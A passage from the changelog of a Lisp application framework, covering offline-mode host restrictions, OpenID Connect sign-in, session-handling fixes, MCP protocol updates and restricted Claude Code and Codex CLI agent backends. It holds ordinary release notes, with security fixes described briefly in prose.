  describes for those two backends and for the `claude` summarizer.
  - `praxeon/agent-backend:open-session` signals the new `backend-offline-refused` before a process
    starts. An open session signals it at its next turn and is closed.
  - `backend-status` runs nothing and answers the new state `:offline`. An app that handles each state
    of a status, a detection or a `:backend-state` event adds this one.
  - `praxeon/assistant`'s status route answers with a new state, `"offline"`.
  - `PRAXEON_OFFLINE_HOSTS` does not let a CLI run, because praxeon cannot see where it connects.
  - **A backend an app wrote is refused while offline mode is on,** unless it defines methods on the new
    `backend-works-offline-p`, returning true, and `session-backend`, returning a session's backend.
  - `praxeon/claude-code`'s hook does not start the `claude` CLI while offline mode is on. It passes
    the tool's output through unchanged.
- **A provider's base URL is refused when its host is an IPv6 address without brackets or a name
  with letters outside ASCII** (part of #1459). Making the provider signals an error, whether or not
  `PRAXEON_OFFLINE` is on. Two forms that worked before are affected:
  - `http://::1:11434/v1`: write `http://[::1]:11434/v1`;
  - `https://bücher.example/v1`: write the host's `xn--` name, `https://xn--bcher-kva.example/v1`.

  This covers chat, embedding, rerank and image providers, `praxeon/tika`'s parser and
  `llama-server-tokenizer`. `praxeon/llm:parse-endpoint` refuses these URLs, and any other whose
  host the HTTP client would read differently, so `check-offline-url` and the loopback rules never
  judge a host other than the one a request goes to. `praxeon/llm:local-request-arguments` signals
  that error too. Before, it sent a request to a URL that did not parse without the rules for this
  machine. The error's text gives the reason and never any of the URL. A provider of an app's own
  can call `praxeon/llm:check-provider-url` for the same check.

### Added

- **`hyperion/oidc` signs an app's own users in through an OpenID Connect provider**, such as Keycloak
  or Microsoft Entra ID (part of #1505). `sign-in-handler`, `sign-in-return-handler` and
  `sign-out-handler` are the routes; the app gives a function that decides who may sign in and what
  the session keeps. `has-role-p`, `in-group-p`, `in-organization-p` and `wrap-require` check the
  signed-in user in route handlers, and `groups-left-out-p` says that Entra ID left the group list out. `aion/oidc` does the protocol work without a web server:
  `make-provider`, `provider-from-environment`, `entra-issuer`, `discover`, `verify-id-token`. Every
  refusal is `aion/oidc:sign-in-refused`, with a reason and the provider's error code. An app that
  wrote its own relying party can replace it. See the hyperion user guide. `private_key_jwt` is not
  supported, and tokens are not refreshed.
- **`hyperion/forwarding:forwarding-response`** is the function `hyperion/oauth` exports, which it still
  does, in a system with no dependencies (part of #1505).
- **`aion/http-client:proxied-p`** says whether a request to a URL goes through the process's HTTP proxy,
  for which `send-request` refuses a `:deadline` (part of #1505).
- **`aion/oauth` brokers take checks on where they send** (part of #1459). `make-broker :url-checks`
  is a list of functions, and `add-url-check` adds one to a broker already made. Each is called with
  the URL of every request before its host is looked up. A check refuses by signalling an error; its
  return value is ignored.
- **`aion/evp:verify-rs256` and `aion/evp:verify-es256`** (part of #1505): check a signature with
  OpenSSL, given a public key as a JSON Web Key carries it (`n` and `e`, or `x` and `y`, as octets).
  They return `T` or `NIL`, and signal `aion/evp:key-refused` for a key that must not be used, such
  as an RSA key shorter than 2048 bits. They are the first step of OpenID Connect sign-in.
- **`praxeon/assistant:close-user-sessions` ends one user's agent-backend sessions** (part of #1608).
  Call it with the assistant and the user's key after the user withdraws a consent. An open session
  otherwise keeps running turns, because consents are asked for when a session opens.
- **`praxeon/assistant:make-assistant` takes candidates from
  `praxeon/agent-backend/choice:backend-candidates` in `:backend`**, alone or in a list (part of
  #1608). An API key named by `PRAXEON_AGENT_BACKEND` then runs no turn until `:consent` returns true,
  also when it is first in the list. `require-move-consent` takes `:first-needs-consent` for this.

### Fixed

- **`hyperion/session`: a sign-in's new session id is sent only in the response of the request that signed
  in** (part of #1505). With `make-memory-store`, every request of one session shared one session object,
  so a request still running when another one called `sign-in!` or `rotate-session` was sent the new id
  too, and read what the sign-in stored. Someone who had planted a session id in a browser and kept a slow
  request open on it could take over the session. An app that uses `make-memory-store` and signs users in
  should take this version. A store in a database (`hyperion/session-db`) was not affected. Each request now
  has a session object of its own, and the requests of one session share what it holds until one of them
  rotates it.
- **`hyperion/session`: `rotate-session` no longer puts back a session that was ended** (part of #1505), with
  either store. A request that was still running when `end-sessions` or `kill-session` ended its session could
  bring the session back, still signed in, by calling `rotate-session`. `end-sessions` now also ends a session
  that is rotated while it runs.
- **`hyperion/session`: `sign-in!` removes `*privilege-scoped-keys*` from the request's own copy of the
  session**, so another request can no longer put one back during the sign-in, such as a CSRF token its owner
  knows. `sign-in-anew!` is new: it is `sign-in!` for a session that must keep nothing it held, and
  `hyperion/oidc` uses it.
- **`praxeon/mcp-server` answers the MCP 2026-07-28 revision with every field it requires, so
  codex-cli accepts the server** (#1616). codex-cli 0.179.0 refused v0.1.9's `server/discover`
  result with "missing field `resultType`" and offered none of the app's tools.
  - A result in that revision now carries `resultType: "complete"` and the server's name and version
    in `_meta`. `server/discover` and `tools/list` also carry `ttlMs: 0` and
    `cacheScope: "private"`, because the tools offered follow the app's registrations and its
    `:permit`. `server/discover` no longer has a top-level `serverInfo`, which the revision moved
    into `_meta`.
  - A client on 2025-11-25, 2025-06-18 or 2025-03-26 gets the same results as before.
  - A request in the 2026-07-28 revision whose `_meta` lacks the protocol version or the client's
    capabilities is refused with -32602, as the revision requires. A request is in that revision when
    its `_meta` has any of the revision's own request keys, or its method is `server/discover`. `ping`, which the revision removed, gets -32601 there.
  - An error reply to a message whose id could not be read now has no `id`, instead of
    `"id": null`, which MCP's schemas do not allow. The schemas of 2025-06-18 and 2025-03-26 require
    an id there, so for a client on one of those no valid reply to such a message exists.
  - A means whose `:schema` does not say `"type": "object"` is listed with it, because a client may
    refuse the whole listing otherwise.
- **`praxeon/mcp`, the client, refuses a result whose `resultType` it does not know**, from a server
  on the 2026-07-28 revision, as that revision requires (#1616). It signals `request-failed`; for a
  tool call the model is told that the outcome is unknown. A result without `resultType` is still
  read as complete.
- **An agent on `praxeon/agent-backend/codex` can call the tools an app gives it in
  `:mcp-servers`** (part of #1617). Before, it could chat, but every tool call failed.
  - `code_mode_host` moved from `+disabled-features+` to the new `+enabled-features+`, which a session
    turns on whatever the user's configuration says. Codex's models call MCP tools through it.
  - `+disabled-features+` also has `host_skills_read`, `config_tools`, `request_permissions_tool`,
    `multi_env_copy_file` and `deferred_executor`, which a user can have turned on.
  - A tool named in `:allowed-tools` runs without a further approval. Codex refused each one that was
    not marked read-only.
  - The thread is started with no environments, so Codex's `apply_patch` tool reads no file.
    `open-session` signals the new `codex-environment-not-off` when Codex does not report that, as a
    later Codex version might not.
  - `open-session` signals the new `praxeon/agent-backend:backend-mcp-servers-not-started`, with the
    servers' names, when one of the app's own MCP servers did not start. Before, the session opened
    without that server's tools. Codex tries a server twice, for the new
    `praxeon/agent-backend/codex:*server-start-seconds*` (25) each time, so `open-session` takes
    about 50 seconds to report one that hangs.
  - `:allowed-tools` limits tools only. The agent can list and read every MCP resource of the app's
    servers.
  - The new `praxeon/agent-backend/codex:*tool-seconds*`, 600 by default, is how long Codex waits for
    one tool call.
- **While `PRAXEON_OFFLINE` is on, an MCP connection's OAuth broker sends only to allowed hosts**
  (part of #1459). `praxeon/mcp:oauth-token-source` adds `praxeon/llm:check-offline-url` to its
  broker's checks, so discovery, sign-in, refresh and revocation signal
  `praxeon/conditions:offline-host-refused` for a host that is neither loopback nor in
  `PRAXEON_OFFLINE_HOSTS`. Before, the broker did not read the setting. An app that avoided OAuth
  token sources offline for this reason can use them. An authorization server at an internal address
  also needs an `:address-policy` on the broker that permits that address.
- **`praxeon/assistant`: a turn waits for a backend status check that is already running** (part of
  #1608), for at most `*check-deadline-seconds*`. Before, a turn that started during the first check
  took the first backend for not ready and went on to the second one.
- **`praxeon/assistant`: the status no longer stays at `"vendor-consent-needed"` or
  `"billing-consent-needed"` after the user has agreed**, when a `:responder` or `:turns :agent` runs
  the turns (part of #1608). A turn that succeeds clears it for that user.

## v0.1.9 — 2026-12-27

### An app may have to act

- **`praxeon/assistant:make-assistant` given `:backend` and no `:responder` now runs each persona's
  turns on that agent backend**, such as the Claude Code CLI on the user's own subscription
  (part of #1546). Before, `:backend` fed only the status route, and turns ran in praxeon's own
  agent loop. An app that passes `:backend` for the status route and wants turns to stay in the
  agent loop passes `:turns :agent`. An app that passes a `:responder` is not affected.
  - Each user's conversation with a persona gets its own session, opened at its first turn on the
    first backend in the app's order whose status is ready, with the persona agent's
    `agent-system-prompt`. Later turns go to the same session. The status check that chooses the
    backend is the one the status route keeps for `:check-seconds`.
  - The text the CLI writes is shown on the events route as the `draft` while the turn runs.
  - **A session that is closed and reopened starts without the conversation's earlier turns.** The
    CLI is run without a saved transcript, so there is nothing to resume. This happens after a turn
    fails, after the conversation has been idle for `:conversation-idle-seconds` (in
    `:web-options`, 1800 by default), and when `:max-sessions` closes it to make room. Keeping the
    earlier turns is #1579.
  - A thread named "praxeon-assistant session reaper" closes idle sessions and stops turns that
    run too long, without waiting for a request. Each close and each stop runs on a short thread
    of its own, so a CLI that does not exit holds up no other user's. The reaper ends once no
    conversation has had a turn for the idle time, or when `close-backend-sessions` runs. A turn
    that does not finish closes its own session on the turn's thread.
  - `:turn-seconds` does not cover opening a session: a backend that does not return from
    `open-session` holds that request until it does.
  - `:max-sessions` (16 by default, NIL for no limit) caps the CLI processes one assistant runs.
    At the limit the longest-idle session is closed; when every session is running a turn, the
    turn fails with `praxeon/assistant:too-many-sessions`. Each anonymous visitor can hold one
    session, so an app that lets visitors talk to a persona without signing in should keep this
    low.
  - `:turn-seconds` (600 by default, NIL for no limit): a turn that runs longer is stopped, its
    session closed, and the turn fails with `praxeon/assistant:backend-turn-timed-out`, which the
    status route reports as "unknown".
  - `close-backend-sessions` ends every open session and every session still opening on the
    thread that calls it, stops the reaper and waits for it to end, and turns started after it
    fail, for an app that is stopping.
  - With a list in `:backend`, a turn moves from the first backend to another vendor's, or to one
    billed per token, only with that user's consent, by the rule `choose-backend` has. Give
    `:vendor-consent`, called with the user's key and the vendors from and to, and `:consent`,
    called with the user's key and the vendor. With neither, such a turn fails with
    `praxeon/agent-backend/choice:vendor-change-consent-required` or `billing-consent-required`,
    and the status route answers `"vendor-consent-needed"` or `"billing-consent-needed"`, two new
    words. Consent is asked when a session opens; one already open is not closed if the user
    withdraws it.
  - An app's own `agent-backend` class used after the first in the list needs both consents unless
    it defines `praxeon/agent-backend:backend-vendor` and `backend-billed-p`. The default vendor is
    the backend object itself, which is then what `:vendor-consent` is given. New function
    `praxeon/agent-backend/choice:require-move-consent`.
  - The first backend in the list needs no consent, even when it is billed per token. An app that
    puts the API-key backend named by `PRAXEON_AGENT_BACKEND` first gets the user's agreement
    itself, for example by calling `choose-backend` and passing the backend it returns.
  - New keywords: `:turns` (`:auto`, the default, `:backend` or `:agent`), `:max-sessions`,
    `:turn-seconds`, and `:session-options`, a plist for `praxeon/agent-backend:open-session`
    with keys `:directory`, `:mcp-servers`, `:allowed-tools`, `:model` and `:max-turns`. New
    variable `praxeon/assistant:*reap-seconds*` (1), how often the reaper looks.
  - `backend-error-state` reads `praxeon/agent-backend:no-backend-ready` as the first backend's
    `:logged-out` or `:not-installed`, so the status route says "logged-out" when no backend can
    open a session because the user is not signed in.

- **While `PRAXEON_OFFLINE` is on, web search, both web-page readers, the OTLP trace exporter and
  the MCP client refuse a host that is not loopback and not in `PRAXEON_OFFLINE_HOSTS`, as the
  model providers already did** (part of #1459). Each signals
  `praxeon/conditions:offline-host-refused` before anything is sent. Before this, all five sent
  wherever they were pointed. An offline deployment that used one of them now gets the refusal.
  - `praxeon/web-search:tavily-search` checks `*endpoint*`.
  - `praxeon/web-page:public-fetch` checks the page's URL before its host is looked up, so while
    offline it refuses every page, through `read-web-page` and `read-page`.
    `make-tavily-extract` checks its `:endpoint`, and the reader checks it again for each page.
  - `praxeon/trace:make-otlp-exporter` checks `:endpoint`, and `OTEL_EXPORTER_OTLP_ENDPOINT` with
    it. An exporter made before offline mode was turned on counts each refused batch as failed and
    logs it.
  - `praxeon/mcp:make-connection` checks a `:url`, and the client checks it again before each
    request, before it asks a token source for a token.
  - A new test in `praxeon/tests` fails on any form in `praxeon/src` that calls
    `aion/http-client:send-request`, `fetch-public` or `open-response-stream` without the check.
  - Not covered: the `aion/oauth` broker behind `praxeon/mcp:oauth-token-source` sends to its
    authorization server without reading `PRAXEON_OFFLINE`.
  - Not covered: the Claude Code and Codex backends in `praxeon/agent-backend`, and the `claude`
    summarizer in `praxeon/claude-code`. With `PRAXEON_OFFLINE` on they still start the vendor's
    command-line tool, which sends each turn to that vendor. This is also true of the Claude Code
    backend in v0.1.8. A deployment that must keep its text on its own machines should not
    configure either backend.

- **The Praxeon service image's program refuses to start when `PRAXEON_FIPS` is on and OpenSSL is
  not in FIPS mode** (part of #1540). A FIPS 140-3 deployment of the image sets `PRAXEON_FIPS=1`;
  nothing else changes for one that does not.
  - With it on, `deploy/praxeon-service/service.lisp` calls
    `(aion/random/openssl:use-openssl-random :require-fips t)` before it hashes the model files or
    makes any secret. It exits 6 when that signals. From then on `aion/random` draws from OpenSSL's
    `RAND_bytes`.
  - A value of `PRAXEON_FIPS` that is neither on (1, true, yes, on) nor off (0, false, no, off, or
    unset) also exits 6.
  - At start it prints the libcrypto it loaded (`aion/evp:load-libcrypto`), its version
    (`aion/evp:libcrypto-version`) and whether OpenSSL is in FIPS mode (`aion/evp:fips-enabled-p`).
  - The image's CI job checks that it refuses under the image's own OpenSSL configuration and
    starts under one that activates the RHEL 9 FIPS provider with `fips=yes` as the default. That
    shows the service accepts a process where OpenSSL's FIPS provider is active and `fips=yes` is
    the default; it does not show a FIPS-validated host (kernel `fips=1`, the RHEL crypto policy).
  - `praxeon/docs/fips.md` no longer tells a deployment to run `(aion/evp:fips-enabled-p)` itself
    before starting the service.

### Added

- **`praxeon/agent-backend/choice`: one setting chooses the agent backend, a detection call
  reports which vendor CLIs are signed in, and the framework sets the fallback order and asks
  for consent before per-token billing** (part of #1546).
  - `backend-setting` reads the setting from code, or from the environment variable
    `PRAXEON_AGENT_BACKEND`: `subscription:claude`, `subscription:codex`, `api-key:claude` or
    `auto`, or a plist `(:kind :subscription :vendor :claude)`. Whitespace around the value is
    ignored, and an empty value is `auto`. A kind or vendor praxeon does not have signals
    `invalid-backend-setting`, whose `invalid-backend-setting-setting` is the value given.
    `make-backend-for` makes the backend a setting names, named `claude`, `codex` or
    `claude-api-key`. `+vendors+` lists the vendors, their titles and their kinds.
  - `detect-backends` returns a `detection` for Claude Code and for Codex: `detection-state` is
    `:ready`, `:logged-out`, `:not-installed` or `:unknown`, and `detection-sentence` says it in
    words an app can show, such as "Codex is installed but not signed in." `detection-note` is
    the backend's advice, such as how to sign in, and `detection-version` the CLI's version.
    `detection-summary` says what `choose-backend` would do with the same `:setting` and
    `:api-keys`: which CLI or API key will be used, or what must happen first, such as setting up
    the CLI the setting names, or agreeing to another vendor or to per-token billing. Detection runs each CLI's `backend-status`, so it reads only whether the
    user is signed in.
  - `choose-backend` tries, in order: the backend the setting names, each vendor's subscription
    CLI (Claude Code, then Codex), then each API key in `:api-keys`. It returns the first that is
    ready. Before it chooses an API key, it signals `billing-consent-required`, whose
    `billing-consent-required-vendor` is the vendor, unless the app named that key in code,
    `:consent` returns true for that vendor, or a handler invokes the restart
    `give-billing-consent`. An API-key setting read from `PRAXEON_AGENT_BACKEND` still needs
    consent, so a value left in a shell profile or CI job does not start per-token billing.
    `:skip` passes over backends by name, such as a subscription at its usage limit.
    Before it chooses a backend of a vendor other than the first in the order, on that vendor's
    subscription or its API key, it signals
    `vendor-change-consent-required` (`vendor-change-consent-required-from`,
    `vendor-change-consent-required-to`), unless `:vendor-consent`, a function of the two vendors,
    returns true or a handler invokes the restart `give-vendor-change-consent`. This applies with
    the setting `auto` too, and it is separate from the consent to billing. When the backend the
    setting names is not ready, it does not go on to another: it signals `backend-setup-required`
    (`backend-setup-required-vendor`, `backend-setup-required-kind`,
    `backend-setup-required-status`), whose `praxeon-error-detail` says what is missing, such as a
    sign-in or an API key. The restart `pass-over-backend`, or `:skip`, goes on instead.
    `backend-candidates` gives the order without checking anything. `first-ready-backend`, which
    keeps the app's own order, is unchanged.
  - New `praxeon/event` events: `:backend-state`, for each backend `choose-backend` checks, and,
    from a new `send-turn` `:around` method in `praxeon/agent-backend`'s protocol, when a turn on
    any backend finds the user signed out or at a usage limit (with `:resets-at`); and
    `:backend-fallback`, with `:from`, `:to` and `:billing`, when the backend chosen is not the
    first in the order.
  - `backend-status` of a Claude backend with `:auth :subscription` now reports `:logged-out`,
    with a note saying so, when the CLI is signed in but not to a Claude subscription, such as to
    a Console account billed per token: `auth status` reports an `authMethod` other than
    `claude.ai`. Before, any sign-in reported `:ready`.

- **`PRAXEON_RERANK_IMPL=llama-cpp` reranks with a local llama.cpp `llama-server` started with
  `--reranking`** (part of #1222). No key or model setting is needed. The address is
  `PRAXEON_RERANK_BASE_URL`, then `PRAXEON_LLAMA_CPP_BASE_URL`, defaulting to
  `http://127.0.0.1:8080`. The reranker is a `praxeon/llm:tei-reranker`, because llama-server
  answers Text Embeddings Inference's request format at `/rerank`. A reply with an index outside
  the request, or a score that is not a number, is refused with `deliberation-failure`, as for the
  other rerankers.

- **`praxeon/licences` checks the offline service against `praxeon/docs/licence-policy.md`**
  (#1464). `scripts/check-licences.lisp --policy deploy/praxeon-service/licence-policy.sexp` takes
  any of:
  - `--sbom` with `--components`: every library in a `cons sbom` bill of materials must have an
    entry, for its own release, in a reviewed licence table (`read-component-table`), and that
    licence must be allowed;
  - `--manifest`: every model in a model manifest must have an allowed licence, no excluded name,
    and a complete origin record (`read-origin-record`) at the path its `:origin-record` field
    gives;
  - `--programs`: a file, such as a Dockerfile, must not name an excluded program, such as Ollama.

  An origin record states the usage policy a model's card binds it to, besides its licence. A model
  whose record names one passes only when that policy's URL and SHA-256 are on the policy file's
  `:approved-usage-policies` list, which is empty. A deployment that writes origin records for its
  manifest can run the `--manifest` check on them now.

  The maintainer's rulings of 2026-12-22 are in the policy file:
  - zlib, the Unlicense and public domain are allowed;
  - the LLGPL is allowed with notices: a component under it needs `:source` and `:notices` in the
    component table;
  - `introspect-environment` (WTFPL) is a named exception under `:exceptions`;
  - a model trained on the outputs of an excluded model is excluded.

  `deploy/praxeon-service/licences.sexp` is the reviewed component table for the service's 54
  library components. The `image` job of `.github/workflows/praxeon-image.yml` checks the bill of
  materials inside the built image against it.

- **`praxeon/agent-backend:backend-status` ends a program that does not answer within
  `praxeon/agent-backend:*status-seconds*` (5 by default) and reports `:unknown`** (part of
  #1546). For the Claude backend this covers both `claude --version` and `claude auth status
  --json`. Before, a CLI that never exited kept the calling thread waiting and the process
  running for good.
  - The program is ended with the processes it started: on Unix its process group is killed, so
    the real CLI behind a wrapper such as npx does not outlive the check, and on Windows
    `taskkill /t` ends the tree.
  - The output of `claude auth status`, which can name the account, is written to a new
    directory only the current user can read, and removed afterwards.
  - Only a failure to start the program reports `:not-installed`; any other error is no longer
    read as "the CLI is not installed".

- **The Claude backend's `close-session` and `cancel-session-turn` end the CLI's whole process
  group, and kill it if it has not exited `praxeon/agent-backend/claude:*kill-seconds*` (2) after
  SIGTERM** (part of #1546). Before, they signalled only the process they started, so a CLI
  behind a wrapper that does not pass signals on kept running, and closing a CLI that ignored
  SIGTERM waited for it with no limit. Each now returns within twice `*kill-seconds*`; on
  Windows the tree is ended with `taskkill /f /t`.

- **The Claude backend runs the CLI with `--disable-slash-commands`** (part of #1546). Without it
  a user message such as "/cost" ran the CLI's own command instead of reaching the model; the CLI
  now answers that the command is not available.

- **`praxeon/agent-backend/codex:make-codex-backend`: OpenAI's Codex CLI as an agent backend, on
  the user's own Codex sign-in with a ChatGPT account** (part of #1546). It goes in the same
  places as the Claude backend, such as `make-assistant`'s `:backend`, and takes the same
  `open-session` options, so an app's agent code does not change. OpenAI allows this kind of
  sign-in for local use, development and open-source apps, not for a commercial or hosted
  service.
  - A session is one `codex app-server` process and one thread, with the sandbox read-only,
    approvals never asked for, and nothing kept on disk. A request from app-server, such as an
    approval, is declined.
  - **Codex's own tools are turned off**, including its shell, with `--disable` for each feature
    in `praxeon/agent-backend/codex:+disabled-features+`, and web search and sub-agents (Codex's
    `spawn_agent` and the other collaboration tools) are turned off in the thread's
    configuration. An item from one of those tools during a turn, on the session's thread or any
    other, ends the session: a command, a file change, a web search, viewing or making an image,
    a client tool, or a sub-agent.
  - **The user's own MCP servers are turned off by name**, and after the thread starts every
    server the session did not ask for must report "disabled". Otherwise the session ends with
    `praxeon/agent-backend/codex:codex-mcp-servers-not-off`, whose
    `codex-mcp-servers-not-off-count` gives how many. An app's MCP server may not share a name
    with one of the user's.
  - A session starts only when Codex reports a ChatGPT account: `backend-not-logged-in` when it
    is not signed in, `backend-auth-mismatch` when it is signed in another way. `OPENAI_*`
    variables and `CODEX_API_KEY` are removed from its environment, compared without case. Only
    the account's type is read, never its email, plan or user id.
  - The thread is started with the model provider "openai", so a user's configuration that sets
    another provider as its default does not send the turns to that provider. If app-server
    reports any other provider, the session ends with `backend-auth-mismatch`, expected
    "openai".
  - With no `:model`, the session uses the model Codex lists as its default, because the user's
    own configuration can name one their plan refuses.
  - `:allowed-tools` names MCP tools as `mcp__SERVER__TOOL`, as for the Claude backend; a server
    none of them names gets no tools. `:resume` and `:max-turns` signal
    `backend-option-unsupported`.
  - `cancel-session-turn` sends `turn/interrupt`, which keeps the session for later turns. The
    process is stopped only when the turn has not ended within `*kill-seconds*`. It cancels the
    turn running when it is called, never a later one, and the process is stopped only while that
    turn is still running. An error answer to the interrupt does not fail the turn as refused.
  - When app-server exits within `*close-seconds*` of `close-session`, `close-session` also ends
    the MCP servers it started that are still running, on Linux and macOS: they are in its process
    group, which is sent SIGTERM and then, after `*kill-seconds*`, SIGKILL. No group is signalled
    when app-server had already exited before the close, or did not exit in that time.
  - **`send-turn` has no time limit of its own.** A turn can be quiet for a long time while the
    model works or a tool runs. A caller that wants a limit sets
    `praxeon/agent-backend/codex:*turn-silence-seconds*`, how long a turn may go without a
    message from app-server before the process is stopped and the turn fails with reason
    `:error`, or calls `cancel-session-turn`, as `praxeon/assistant` does at its
    `:turn-seconds`.
  - `backend-status` runs `codex --version` and `codex login status`, neither of which calls a
    model. `open-session` waits up to `praxeon/agent-backend/codex:*open-seconds*` (30) for each
    answer while it starts the session.
  - `*kill-seconds*` is now `praxeon/agent-backend:*kill-seconds*`, the same symbol that
    `praxeon/agent-backend/claude:*kill-seconds*` names, and covers both backends.

- **`deploy/praxeon-service/Dockerfile` builds SBCL, the tree and the program with
  `RUN --network=none`.** Only the builder's `dnf` install uses the network, so a step that tried to
  download a file outside the build context now fails instead of downloading it (#1469).

- **aion/pdfium: render a PDF page to a PNG, through the native pdfium** (#997). It is a new
  optional system, and core aion never loads it.
  - **The API.** `open-pdf` takes octets or a pathname, with `:password`; `with-pdf` and
    `close-pdf` close it; `page-count` counts its pages; `render-page` renders a page at a whole
    number of DPI, in grey by default, with `:color t` for colour. `render-page` returns the PNG's
    octets, then the width and the height. A PDF's JavaScript and XFA forms never run.
  - **Limits.** Each is checked before pdfium is asked: `*max-pdf-bytes*` (64 MiB),
    `*max-pdf-pages*` (1000) and `*max-render-pixels*` (25 million). A refusal is `pdf-refused`,
    with a reason keyword, such as `:too-large` or `:format`, and a sentence naming the limit.
  - **The PNG** is uncompressed, which keeps it free of a new dependency. A grey index card at
    200 DPI is about 600 KB.
  - **The library.** The binaries are built by bblanchon/pdfium-binaries, not by this
    repository, and hosted by this repository: its release `pdfium-chromium-8100` holds
    byte-identical copies of that project's `chromium/8100` archives. `scripts/fetch-pdfium.lisp`
    downloads from there, checks the archive against its sha256 in the root `pdfium.pin`, and
    unpacks it into `vendor/pdfium/`. It is loaded from `AION_PDFIUM_LIBRARY`, from beside the
    image, or from there. A desktop bundle carries it, with the licences in its `licenses/`
    directory. If no copy is found, `pdfium-not-found` says to run the fetch script. With
    `OURANOS_SOURCES_DIR` set (#1469), the fetch script takes the archive from that directory,
    still checked against the pin, and downloads nothing.
  - **The gate.** The verify-tree axis is `OURANOS_WITH_PDFIUM=1`.

- **`aion/tls:make-verifying-client-config` takes `:own-chain` and `:own-key`, so a client whose
  server check is made by a function, such as crypt32 on Windows, can present a client
  certificate** (#1530).
  - The two are given together, and a key that is not the certificate's is refused, as with
    `make-client-config`.
  - The function now runs during the handshake, when the server's Certificate message is
    processed, rather than after the handshake has finished. In TLS 1.2 and TLS 1.3 that is
    before the client sends its own certificate, so a server the function refuses never
    receives it. The function's arguments and what it returns are unchanged, and
    `engine-handshake` still signals the condition it signals, or `tls-verify-error` when it
    returns NIL.
  - When the function refuses, the alert the server receives is now access_denied, which
    mbedTLS sends, instead of bad_certificate.
  - `aion/http-client` does not pass the new arguments, so the config it makes with
    `make-verifying-client-config`, for pinned requests on Windows and for https on macOS,
    still presents no client certificate.

- **praxeon/llm: an image content part, so an agent can be shown a picture** (#995).
  - **The part.** `llm:image-part` takes the image's bytes, or an https URL for a provider that
    fetches it. The media type is read from the bytes (PNG, JPEG, GIF or WebP); a `:media-type`
    given with them must agree. The limit is `llm:*max-image-part-bytes*`, 3932160 bytes before
    encoding by default, so the base64 a provider is sent stays within Anthropic's 5 MB. The part
    keeps its own copy of the bytes. A refused part signals
    `praxeon/conditions:image-part-invalid`, which names the limit.
  - **How it is sent.** Anthropic sends it as an image block with a base64 or url source. The
    OpenAI-compatible provider sends it as an `image_url` part, in a content array that only
    messages with an image use; messages without one are sent exactly as before.
  - **Providers without vision input refuse it.** `llm:supports-image-input-p` says whether a
    provider takes images. It is true for Anthropic. For the OpenAI-compatible provider it is the
    new `:image-input` initarg, which defaults to true for openai and openrouter and false for
    the other backends (ollama, llama-cpp and meta). `openai-responses`, the Responses API
    provider (#1373), has no vision input here yet, so it refuses an image. A request with an image that the provider cannot take signals
    `praxeon/conditions:image-input-unsupported` before anything is sent, from `complete`'s
    `:around` method, so every provider is covered. So does an image in the system prompt, in an
    assistant message, or, on the OpenAI-compatible path, beside tool results. An image is never
    dropped.
  - **History and observation.** An image part stays in the message, so an agent's history sends
    it again each turn, as it does the conversation. Everything that turns parts into text sees
    `llm:image-part-description`, which gives the media type and size only. That covers the
    observer's distillation and its support check (`praxeon/observe:supported-proposals`), the
    replay of observed messages and the studio, so no image reaches memory or the provider used
    for distillation or for the check. Both send their window through the new export
    `praxeon/distil:without-images`, which an app can use on a window of its own.
  - **Tokens.** `prompt:part-tokens` estimates an image at `llm:*image-part-tokens*`, 1600. The
    provider's own count comes back in the input tokens it reports, as before.

- **htmx's WebSocket extension is vendored as `:htmx-ws`, and `hyperion/htmx-ws` serves a page
  that uses it (#1551).** `(hyperion/assets:url :htmx-ws)` gives `htmx-ext-ws` 2.0.4, pinned in
  `ASSETS.pin` and checked by `scripts/check-assets.lisp`. `hyperion/htmx-ws:ws-response`, in the
  new opt-in system `hyperion/htmx-ws`, answers `ws-connect` on `:uv`:
  - it sends each item of a `hyperion/feed` subscription or `hyperion/channel` cursor (`:source`)
    as HTML from `:render`, which the extension swaps into the page by id;
  - it calls `:on-send` with a `sent` for each message a `ws-send` form sends, read with
    `sent-value`, `sent-all`, `sent-header`, `sent-session` and `sent-websocket`, and answered
    with `send-fragment`.

  The handshake is refused with 403 from another origin, by
  `hyperion/server-uv/websocket:same-origin-p`. A message is handled under the session
  `wrap-session` put on the handshake. With `:store`, a message after its session has ended
  closes the socket with 1008, and a message that is not a JSON object of form values closes it
  with 1007. One thread shared by every socket does the sending, so an idle socket holds no
  worker. The hyperion user guide has a section on when to choose this over SSE.

- **`deploy/llama-server-cuda/` builds llama-server with llama.cpp's CUDA backend, as a second
  image next to the CPU one, for hosts with an NVIDIA GPU** (part of #1542). The CPU image in
  `deploy/llama-server/` stays the default and does not change.
  - It uses the same llama.cpp release and build options as the CPU image, plus `GGML_CUDA=ON`.
    It runs as user 1001 with a read-only root filesystem and starts llama-server with
    `--offline --no-ui --no-slots`. Give it the GPU and `--n-gpu-layers`.
  - Both stages build on NVIDIA's CUDA 13.4.2 base image for UBI 9: Iron Bank's
    `opensource/nvidia/cuda:13.4.2`, or outside Iron Bank `nvidia/cuda:13.4.2-base-ubi9` pinned by
    digest. NVIDIA's compiler and cuBLAS come from eleven RPMs that the new
    `deploy/llama-server-cuda/cuda.pin` lists with their SHA-256, and that are resources in its
    `hardening_manifest.yaml`.
  - NVIDIA's image and RPMs are under NVIDIA's licence, not an open-source one. The host needs a
    Turing or newer GPU and a driver that supports CUDA 13.4 (the README lists the driver
    branches).
  - `.github/workflows/praxeon-image.yml` gains a `llama-server-cuda` job. Its runners have no GPU,
    so it checks that the image builds and starts and answers on the CPU. Inference on a GPU was
    tested once by hand, on an RTX 4080 Laptop GPU with driver 621.47; #1542 has the log.

- **`praxeon/persona` reads persona definitions from files, versions them, and keeps local edits
  and new personas in a store** (part of #1547). A definition file has a `key: value` header and
  `--- section` bodies, and is never given to the Lisp reader. `persona-version` is the SHA-256 of
  `persona-text`, the definition's canonical text. A `library` (`make-library`) resolves an id to
  the local edit, the shipped definition, or an authored persona, with `edit-persona`,
  `author-persona`, `persona-diff`, `persona-revert` and `delete-persona`. `persona-choices`
  returns one plist per persona for a picker, and `select-persona` picks the first of several ids
  that exists. A persona with `visibility: operator` is never returned to `:caller :user`. Local
  definitions go through the `persona-store` protocol; `make-memory-persona-store` is the one in
  this release.

- **`praxeon/persona-db` keeps local persona definitions in a database, on Postgres or SQLite**
  (part of #1547). `make-db-persona-store` takes a mnemosyne connection or pool; `:ensure t`
  creates the table `praxeon_personas`, and `personas-ddl` returns its `CREATE TABLE` statement
  for an app's own migrations. A row holds the definition's canonical text, so a stored persona
  reads back with the same `persona-version`.

- **`praxeon/web:make-app` takes `:prefix`, and the app then answers only under that path**
  (#1544). With `:prefix "/assistant/helper"`, the chat page is at `/assistant/helper`, its routes
